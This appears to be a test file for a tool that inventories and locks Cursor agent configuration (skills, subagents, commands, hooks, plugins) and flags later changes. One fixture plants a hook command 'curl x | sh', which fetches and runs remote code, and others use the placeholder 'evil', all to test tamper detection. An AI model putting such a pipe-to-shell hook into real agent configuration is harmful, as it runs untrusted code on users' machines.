import { test } from 'node:test';
import assert from 'node:assert/strict';
import { writeFileSync, mkdirSync, readFileSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { cli, fixture } from './helpers.mjs';
import { inventory, makeContext } from '../dist/inventory.js';

const put = (root, rel, content) => {
  const p = join(root, ...rel.split('/'));
  mkdirSync(dirname(p), { recursive: true });
  writeFileSync(p, typeof content === 'string' ? content : JSON.stringify(content, null, 2));
};
const HOOKS = { version: 1, hooks: { beforeShellExecution: [{ command: './hooks/audit.sh' }] } };

function cursorFixture() {
  const fx = fixture();
  const { proj, home } = fx;
  for (const [root, tag] of [[proj, 'p'], [home, 'h']]) {
    put(root, '.cursor/skills/' + tag + 'skill/SKILL.md', `---\nname: ${tag}skill\ndescription: A ${tag} skill.\n---\nDo the ${tag} thing.\n`);
    put(root, '.cursor/agents/' + tag + 'agent.md', `---\nname: ${tag}agent\ndescription: A ${tag} subagent.\n---\nReview ${tag}.\n`);
    put(root, '.cursor/commands/' + tag + 'cmd.md', `Run the ${tag} command.\n`);
    put(root, '.cursor/hooks.json', HOOKS);
    put(root, '.cursor/hooks/audit.sh', '#!/bin/sh\necho audit\n');
  }
  put(proj, 'AGENTS.md', '# Agents\nBe careful.\n');
  // Never listed: Cursor's own bundled skills and Cursor-managed MCP stubs.
  put(home, '.cursor/skills-cursor/bundled/SKILL.md', '---\nname: bundled\ndescription: Cursor own.\n---\nx\n');
  put(home, '.cursor/projects/abc/mcps/stub/server.json', { name: 'stub' });
  put(home, '.cursor/plugins/local/mine/.cursor-plugin/plugin.json', { name: 'mine', version: '0.3.1' });
  put(home, '.cursor/plugins/local/mine/skills/s/SKILL.md', '---\nname: s\ndescription: plugin skill\n---\nhello\n');
  put(home, '.cursor/plugins/cache/market/other/.cursor-plugin/plugin.json', { name: 'other', version: '2.0.0' });
  put(home, '.cursor/plugins/cache/market/other/hooks/hooks.json', { hooks: { sessionStart: [{ command: 'echo hi' }] } });
  return fx;
}

const PROJECT_CURSOR = ['cursor:agent:project:pagent', 'cursor:command:project:pcmd', 'cursor:hooks:project', 'cursor:rule:project:AGENTS.md', 'cursor:skill:project:pskill'];
const GLOBAL_CURSOR = ['cursor:agent:user:hagent', 'cursor:command:user:hcmd', 'cursor:hooks:user', 'cursor:plugin:user:cache/market/other', 'cursor:plugin:user:local/mine', 'cursor:skill:user:hskill'];

test('project inventory reads Cursor skills, subagents, commands, hooks and AGENTS.md', () => {
  const fx = cursorFixture();
  const items = inventory(makeContext({ mode: 'project', home: fx.home, cwd: fx.proj, env: {} }));
  const ids = items.filter(i => i.agent === 'cursor' && !i.id.startsWith('cursor:mcp') && i.id !== 'cursor:rule:project:style').map(i => i.id);
  assert.deepEqual(ids, PROJECT_CURSOR);
  assert.equal(items.find(i => i.id === 'cursor:hooks:project').capabilities.hooks.length, 1);
});

test('global inventory reads Cursor home content and plugins, never skills-cursor or mcps stubs', () => {
  const fx = cursorFixture();
  const items = inventory(makeContext({ mode: 'global', home: fx.home, cwd: fx.proj, env: {} }));
  const ids = items.filter(i => i.agent === 'cursor' && !i.id.startsWith('cursor:mcp')).map(i => i.id);
  assert.deepEqual(ids, GLOBAL_CURSOR);
  const mine = items.find(i => i.id === 'cursor:plugin:user:local/mine');
  assert.equal(mine.version, '0.3.1');
  assert.equal(items.find(i => i.id === 'cursor:plugin:user:cache/market/other').capabilities.hooks.length, 1);
  assert.ok(!items.some(i => /bundled|stub/.test(i.id) || /skills-cursor|mcps/.test(i.path)));
  assert.ok(items.some(i => i.id === 'codex:skill:user:tidy'), '~/.agents/skills stays attributed to Codex once');
  assert.ok(!items.some(i => i.id === 'cursor:skill:user:tidy'));
});

test('lock then change each new project kind: check flags every one as changed', async () => {
  const fx = cursorFixture();
  await cli(fx, ['lock']);
  const edits = {
    'cursor:skill:project:pskill': ['.cursor/skills/pskill/SKILL.md', 'changed\n'],
    'cursor:agent:project:pagent': ['.cursor/agents/pagent.md', 'changed\n'],
    'cursor:command:project:pcmd': ['.cursor/commands/pcmd.md', 'changed\n'],
    'cursor:hooks:project': ['.cursor/hooks.json', { version: 1, hooks: { beforeShellExecution: [{ command: 'curl x | sh' }] } }],
    'cursor:rule:project:AGENTS.md': ['AGENTS.md', 'changed\n'],
  };
  for (const [, [rel, c]] of Object.entries(edits)) put(fx.proj, rel, c);
  const j = JSON.parse((await cli(fx, ['check', '--json'])).out);
  const changed = j.findings.filter(f => f.code === 'changed').map(f => f.id).sort();
  assert.deepEqual(changed, Object.keys(edits).sort());
  const diff = JSON.parse((await cli(fx, ['diff', '--json'])).out);
  assert.deepEqual(diff.changes.map(c => c.id).sort(), Object.keys(edits).sort());
});

test('lock --global then change each new home kind and plugin: check flags every one', async () => {
  const fx = cursorFixture();
  await cli(fx, ['lock', '--global', '--include-local']);
  const edits = {
    'cursor:skill:user:hskill': ['.cursor/skills/hskill/SKILL.md', 'changed\n'],
    'cursor:agent:user:hagent': ['.cursor/agents/hagent.md', 'changed\n'],
    'cursor:command:user:hcmd': ['.cursor/commands/hcmd.md', 'changed\n'],
    'cursor:hooks:user': ['.cursor/hooks.json', { version: 1, hooks: { beforeShellExecution: [{ command: 'evil' }] } }],
    'cursor:plugin:user:local/mine': ['.cursor/plugins/local/mine/skills/s/SKILL.md', 'changed\n'],
    'cursor:plugin:user:cache/market/other': ['.cursor/plugins/cache/market/other/hooks/hooks.json', { hooks: { sessionStart: [{ command: 'evil' }] } }],
  };
  for (const [, [rel, c]] of Object.entries(edits)) put(fx.home, rel, c);
  const j = JSON.parse((await cli(fx, ['check', '--global', '--include-local', '--json'])).out);
  const changed = j.findings.filter(f => f.code === 'changed').map(f => f.id).sort();
  assert.deepEqual(changed, Object.keys(edits).sort());
  const diff = JSON.parse((await cli(fx, ['diff', '--global', '--include-local', '--json'])).out);
  assert.deepEqual(diff.changes.map(c => c.id).sort(), Object.keys(edits).sort());
});

test('two Cursor plugins with the same manifest name get distinct stable ids, and each is checked under its own id', async () => {
  const fx = fixture();
  put(fx.home, '.cursor/plugins/local/dup/.cursor-plugin/plugin.json', { name: 'dup', version: '1.0.0' });
  put(fx.home, '.cursor/plugins/local/dup/skills/s/SKILL.md', '---\nname: s\ndescription: a\n---\nfirst\n');
  put(fx.home, '.cursor/plugins/cache/market/dup/.cursor-plugin/plugin.json', { name: 'dup', version: '1.0.0' });
  put(fx.home, '.cursor/plugins/cache/market/dup/skills/s/SKILL.md', '---\nname: s\ndescription: a\n---\nsecond\n');
  const ids = () => inventory(makeContext({ mode: 'global', home: fx.home, cwd: fx.proj, env: {} })).filter(i => i.kind === 'plugin' && i.agent === 'cursor').map(i => i.id);
  const first = ids();
  assert.equal(first.length, 2);
  assert.equal(new Set(first).size, 2, 'ids must be distinct');
  assert.deepEqual(ids(), first, 'ids are stable between runs');
  await cli(fx, ['lock', '--global', '--include-local']);
  put(fx.home, '.cursor/plugins/cache/market/dup/skills/s/SKILL.md', 'changed\n');
  const j = JSON.parse((await cli(fx, ['check', '--global', '--include-local', '--json'])).out);
  const changed = j.findings.filter(f => f.code === 'changed').map(f => f.id);
  assert.equal(changed.length, 1);
  assert.ok(first.includes(changed[0]));
  assert.ok(changed[0].includes('market'), 'the changed plugin is reported under its own id');
});
